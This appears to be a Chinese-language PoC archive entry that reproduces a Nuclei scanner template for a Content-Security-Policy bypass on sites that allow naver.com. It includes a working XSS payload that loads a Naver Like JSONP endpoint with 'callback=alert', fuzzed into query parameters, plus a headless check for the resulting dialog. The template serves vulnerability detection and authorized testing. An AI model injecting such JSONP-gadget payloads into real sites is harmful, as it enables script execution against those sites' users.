---
title: 'naver-like-csp-bypass: Content-Security-Policy Bypass - Naver Like'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Naver Like
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/naver-like-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/rSwXkbjRuG7KFeiLHAIwoOxmhjVinb6W1aVUGSguLmiVVzwW6RkdWTgb9lWlNHGJwf9usFfR7cUqrzmCiDjs6QRA9l-5k0-ljQ0NLJ6_NYPi1GFr
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hg2lee.tistory.com/entry/Content-Security-PolicyCSP-Bypass
- https://www.giac.org/paper/gwapt/8252/content-security-policy-bypass-exploiting-misconfigurations/171869
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://velog.io/@silver35/Bypass-CSP
---

# naver-like-csp-bypass: Content-Security-Policy Bypass - Naver Like

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rSwXkbjRuG7KFeiLHAIwoOxmhjVinb6W1aVUGSguLmiVVzwW6RkdWTgb9lWlNHGJwf9usFfR7cUqrzmCiDjs6QRA9l-5k0-ljQ0NLJ6_NYPi1GFr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Naver Like
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: naver-like-csp-bypass

info:
  name: Content-Security-Policy Bypass - Naver Like
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,naver-like,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "naver.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: naver_like_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://common.like.naver.com/v1/search/contents?callback=alert&q=x"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "naver_like_csp_xss == true"
# digest: 490a0046304402204a82fde51da26440d3cdb0dc15be60174d5628bbd1a034bb1be7e7579a9f3174022076fe69b23558fa77cc585447bb424ecc97ab296758457d630dfd71a06fbd6762:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_naver-like-csp-bypass-content-security-policy-bypass-naver-like.yaml`](../../pocs/2025/2025_naver-like-csp-bypass-content-security-policy-bypass-naver-like.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/naver-like-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hg2lee.tistory.com/entry/Content-Security-PolicyCSP-Bypass
- https://www.giac.org/paper/gwapt/8252/content-security-policy-bypass-exploiting-misconfigurations/171869
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://velog.io/@silver35/Bypass-CSP
